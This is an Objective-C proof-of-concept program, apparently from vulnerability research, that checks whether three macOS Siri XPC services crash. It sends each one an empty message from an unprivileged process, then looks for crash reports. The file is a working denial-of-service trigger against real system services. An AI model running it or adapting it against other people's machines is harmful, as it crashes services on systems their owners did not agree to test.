/*
 * siri_xpc_crash.m — Verify Siri XPC service crash bugs
 *
 * Tests: siriinferenced, siri.context.service, siriknowledged
 * Expected: all 3 crash on any XPC message from unprivileged
 *
 * Build: clang -framework Foundation -o siri_xpc_crash siri_xpc_crash.m
 */

#import <Foundation/Foundation.h>

static void test_service(const char *name) {
    @autoreleasepool {
        NSString *serviceName = [NSString stringWithUTF8String:name];

        /* Check if the service is running before */
        NSTask *before = [[NSTask alloc] init];
        [before setLaunchPath:@"/usr/bin/pgrep"];
        [before setArguments:@[@"-f", serviceName]];
        NSPipe *pipe1 = [NSPipe pipe];
        [before setStandardOutput:pipe1];
        [before setStandardError:[NSPipe pipe]];
        [before launch];
        [before waitUntilExit];

        /* Connect and send empty message */
        xpc_connection_t conn = xpc_connection_create_mach_service(
            name, NULL, 0);

        if (!conn) {
            printf("  [%s] FAIL: couldn't create connection\n", name);
            return;
        }

        xpc_connection_set_event_handler(conn, ^(xpc_object_t event) {
            /* ignore */
        });
        xpc_connection_resume(conn);

        /* Send empty dictionary */
        xpc_object_t msg = xpc_dictionary_create(NULL, NULL, 0);
        xpc_object_t reply = xpc_connection_send_message_with_reply_sync(
            conn, msg);

        const char *type = xpc_get_type(reply) == XPC_TYPE_ERROR ?
            "ERROR" : "REPLY";
        printf("  [%s] sent empty dict, got: %s\n", name, type);

        if (xpc_get_type(reply) == XPC_TYPE_ERROR) {
            if (reply == XPC_ERROR_CONNECTION_INTERRUPTED) {
                printf("  [%s] CONNECTION_INTERRUPTED — service CRASHED\n", name);
            } else if (reply == XPC_ERROR_CONNECTION_INVALID) {
                printf("  [%s] CONNECTION_INVALID — service rejected\n", name);
            } else {
                printf("  [%s] other error\n", name);
            }
        }

        /* Small delay for crash to register */
        usleep(500000);

        /* Check crash reports */
        printf("  [%s] checking for crash report...\n", name);
        NSTask *find = [[NSTask alloc] init];
        [find setLaunchPath:@"/bin/ls"];
        [find setArguments:@[@"-lt",
            @"/Library/Logs/DiagnosticReports/"]];
        NSPipe *pipe2 = [NSPipe pipe];
        [find setStandardOutput:pipe2];
        [find setStandardError:[NSPipe pipe]];
        [find launch];
        [find waitUntilExit];

        NSData *output = [[pipe2 fileHandleForReading] readDataToEndOfFile];
        NSString *listing = [[NSString alloc] initWithData:output
            encoding:NSUTF8StringEncoding];

        /* Look for recent crash */
        NSString *search = [[serviceName componentsSeparatedByString:@"."]
            lastObject];
        if ([listing containsString:search]) {
            printf("  [%s] CRASH REPORT FOUND — VERIFIED\n", name);
        } else {
            printf("  [%s] no crash report (may use different name)\n", name);
        }

        xpc_connection_cancel(conn);
    }
}

int main() {
    printf("Siri XPC Crash Verification\n");
    printf("===========================\n");
    printf("PID: %d, UID: %d\n\n", getpid(), getuid());

    const char *services[] = {
        "com.apple.siriinferenced",
        "com.apple.siri.context.service",
        "com.apple.siriknowledged",
        NULL
    };

    for (int i = 0; services[i]; i++) {
        printf("\nTesting: %s\n", services[i]);
        test_service(services[i]);
    }

    printf("\n=== DONE ===\n");
    return 0;
}
